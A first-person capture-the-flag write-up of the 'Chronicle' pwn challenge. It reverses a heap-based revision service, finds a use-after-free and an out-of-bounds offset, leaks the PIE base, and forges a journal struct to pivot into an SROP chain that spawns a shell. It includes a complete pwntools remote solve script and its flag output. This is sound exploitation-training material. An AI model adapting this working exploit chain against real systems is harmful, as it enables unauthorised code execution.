# Chronicle — Backdoor CTF 2026

Same deal as the other Backdoor CTF writeup: the prompt only gave the flag format, `flag{50M3_L33t_5tr1nG}`. Chronicle was the 500-point pwn problem (author d3let3, 11 solves): `nc 136.71.32.116 6025`, `public(2).zip`, with the hint "Every draft keeps its past." and a warning to beware of decoys and honeypots. I took that warning seriously — there were two copies of the `challenge` binary in my downloads folder — and worked out of a clean `/tmp/opencode/chronicle` directory with the zip's `run.sh` and `lib/`.

## What the service actually does

It's a "revision service" console: you add drafts, close them, read and edit them, add displays, register a journal, `apply` the journal, and `show` the board. It's a PIE with full RELRO, canaries, not stripped — so reversing was mostly a matter of objdump/Ghidra rather than fighting protections. It runs on **scudo**, which matters because the heap layout isn't the glibc one you might expect.

Each `drafts[]` entry is 0x18 bytes: `{ptr, size, in_use, is_dossier}`. Three behaviours stood out once I had the decompilation:

- `draft close` calls `free(ptr)` and only clears `in_use`; the pointer stays in the table.
- `read` resolves entries with `find_any`, which only checks `ptr != 0`, so a closed draft can still be read — that's a use-after-free right there.
- `span_check` allows `pos = -0x40` when the entry is small (`size < 0x101`), so `edit`/`read` reach 0x40 bytes *before* the buffer. That gets at the scudo chunk header and the neighbouring metadata.

## The dead end I had to clear first

I wasted a good chunk of the session hunting for a one-gadget or a clean stack pivot. I first just ran the console locally (`timeout 5 ./run.sh` with `manual` typed in), which didn't tell me much. Then it was objdump into `dis.txt`, a Ghidra `analyzeHeadless` run with a `DumpDecomp.java` post-script, `pwntools`' `ROP(e)`, a bunch of `r2 -q -c '/R ...'` searches, and finally a capstone sweep over the text segment looking for short gadget sequences. The useful gadgets were all in the binary, but only after that sweep:

- `mov rsp, rdx ; ret` at PIE+0x30d0
- `pop rax ; ret` at PIE+0x30b0
- `syscall ; ret` at PIE+0x30c0

Once I had those three, the whole thing turned into a SROP problem and the gadget hunt could stop.

## Leaking PIE through the display UAF

`display add` mallocs 0x100 bytes and stores `render_entry` (PIE+0x1210) at offset 0x18. After `display close`, a `draft add 256` reuses the same chunk, and `read` prints the stale function pointer:

```text
PANEL...  \x10\xb2\xcd\xd14\x7f  ->  render_entry = 0x7f34d1cdb210, PIE = 0x7f34d1cda000
```

The same leak showed up in the exploit locally as `render_entry=0x7f8986125210  PIE=0x7f8986124000` and remotely as `render_entry=0x7c824055b210  PIE=0x7c824055a000`. That's all the ASLR information I needed.

## The other dead end: the exploit that silently did nothing

My first `exploit.py` run locally got the leak and printed `journal idx=1 reused as draft idx=2`, then... nothing. No shell, no error. The problem wasn't the logic, it was the I/O timing: the binary reads the `edit`/`apply` command line and then reads the raw bytes in a separate step, and my script fired both so fast that they got consumed together. The fix was two tiny sleeps:

```python
old:  p.sendline(f'edit {D} 0 128'.encode())
      p.recvuntil(b'chronicle# ')
      p.send(bytes(fake))
      p.recvuntil(b'chronicle# ')
new:  p.sendline(f'edit {D} 0 128'.encode())
      time.sleep(0.05)
      p.send(bytes(fake))
      p.recvuntil(b'chronicle# ')
```

```python
old:  p.sendline(f'apply {APPLY_LEN}'.encode())
      p.recvuntil(b'chronicle# ')
      p.send(bytes(payload))
      p.recvuntil(b'chronicle# ')
new:  p.sendline(f'apply {APPLY_LEN}'.encode())
      time.sleep(0.05)
      p.send(bytes(payload))
      p.recvuntil(b'chronicle# ')
```

After that, `PWNED` and a local shell (`uid=1000(novacreme)`). Small, unglamorous fix, but it was the difference between "nothing happens" and root-adjacent.

## Forging the journal and pivoting into SROP

This is the part where it all came together. `journal add` registers its 0x80-byte allocation as draft index J with `is_dossier=1`. `draft close J` frees it while the global `dossier` pointer still points at it; `draft add 128` gets the chunk back as draft D, and `edit D 0 128` overwrites the journal fields:

- `+0x00` `"JRNL"` and `+0x48` `0x33` pass `entry_check`
- `+0x10` destination `board_state`, `+0x18` length, `+0x20` capacity 0x800

`apply` then writes into `board_state`. I set `board_state+0x40 = mov rsp, rdx; ret` and `board_state+0x48 = chain address`, and `show` calls it with `rdx` pointing at the chain. The chain is `pop rax; 15; syscall`, which triggers `rt_sigreturn` with a forged frame; the restored context executes `execve("/bin/sh", 0, 0)`.

Remotely the shell came back as `uid=1001(hacker)` and the directory listing showed `flag.txt` (55 bytes, root-owned but group-readable). My first command only tried `/flag*`, which found nothing. I changed one line:

```python
old:  p.sendline(b'echo PWNED; id; cat /flag* 2>/dev/null; ls -la')
new:  p.sendline(b'echo PWNED; id; cat flag.txt /flag* 2>/dev/null; ls -la')
```

and got:

```
PWNED
uid=1001(hacker) gid=1001(hacker) groups=1001(hacker)
flag{you_think_im_crazy_the_way_ive_been_cooking_this}
-rw-r----- 1 root hacker    55 Dec 18 08:20 flag.txt
```

## The script that worked

This is the complete remote solve script. The version I actually iterated on lived at `/tmp/opencode/chronicle/exploit.py` (with local/remote switches and debug logging), but that directory is gone now; this is the cleaned-up remote form I kept in the notes.

```python
#!/usr/bin/env python3
from pwn import *
import re, time

context.binary = ELF('./challenge', checksec=False)
context.log_level = 'error'

HOST, PORT = '136.71.32.116', 6025
PIE_LEAK_OFF = 0x1210      # render_entry
PIVOT, POP_RAX, SYSCALL = 0x30d0, 0x30b0, 0x30c0
BOARD, APPLY_LEN = 0xb000, 0x300
CHAIN, BIN_SH = BOARD + 0x50, BOARD + 0x200

p = remote(HOST, PORT)
p.recvuntil(b'chronicle# ')

def cmd(s):
    p.sendline(s.encode()); p.recvuntil(b'chronicle# ')

def cmd_recv(s):
    p.sendline(s.encode()); return p.recvuntil(b'chronicle# ')

# 1) PIE leak: display UAF reused by a 0x100 draft
cmd('display add'); cmd('display close'); cmd('draft add 256')
data = cmd_recv('read 0 0 48')
i = data.index(b'PANEL')
pie = u64(data[i+0x18:i+0x20]) - PIE_LEAK_OFF
log.success(f'PIE = {pie:#x}')

# 2) journal UAF -> forge struct
r = cmd_recv('journal add')
J = int(re.search(rb'journal 0x([0-9a-f]+)', r).group(1), 16)
cmd(f'draft close {J}')
r = cmd_recv('draft add 128')
D = int(re.search(rb'draft 0x([0-9a-f]+)', r).group(1), 16)

fake = bytearray(0x80)
fake[0:4] = b'JRNL'
fake[0x10:0x18] = p64(pie + BOARD)   # apply destination
fake[0x18:0x20] = p64(APPLY_LEN)     # apply length
fake[0x20:0x28] = p64(0x800)         # capacity
fake[0x48:0x50] = p64(0x33)          # magic
p.sendline(f'edit {D} 0 128'.encode()); time.sleep(0.05)
p.send(bytes(fake)); p.recvuntil(b'chronicle# ')

# 3) apply SROP payload into board_state
payload = bytearray(APPLY_LEN)
payload[0x40:0x48] = p64(pie + PIVOT)   # board_state+0x40: fn pointer
payload[0x48:0x50] = p64(pie + CHAIN)   # board_state+0x48: rdx = new rsp
chain = p64(pie + POP_RAX) + p64(15) + p64(pie + SYSCALL)
frame = SigreturnFrame()
frame.rax, frame.rdi, frame.rsi, frame.rdx = constants.SYS_execve, pie + BIN_SH, 0, 0
frame.rip, frame.rsp = pie + SYSCALL, pie + BOARD + 0x800
off = CHAIN - BOARD
payload[off:off+len(chain)] = chain
payload[off+len(chain):off+len(chain)+len(bytes(frame))] = bytes(frame)
payload[0x200:0x208] = b'/bin/sh\x00'

p.sendline(f'apply {APPLY_LEN}'.encode()); time.sleep(0.05)
p.send(bytes(payload)); p.recvuntil(b'chronicle# ')

# 4) trigger: show -> indirect call -> pivot -> rt_sigreturn -> execve
p.sendline(b'show'); time.sleep(0.4)
p.sendline(b'cat flag.txt')
time.sleep(0.5)
print(p.recv(timeout=3).decode(errors='replace'))
```

```
flag{you_think_im_crazy_the_way_ive_been_cooking_this}
```

## Lessons

- A dangling pointer plus an allocator that reuses same-size chunks is usually all you need — the "closed" draft was never really gone, and that gave me both the PIE leak and the journal forgery.
- If a heap exploit silently does nothing, suspect the I/O before the logic. A missing 50 ms between a command and its payload cost me a whole debugging round.
- Don't get married to one gadget-hunting tool. pwntools and radare2 didn't surface the pivot; a plain capstone sweep did.
- And yes, check both `flag.txt` and `/flag*` — the first one was sitting right there in the service directory.
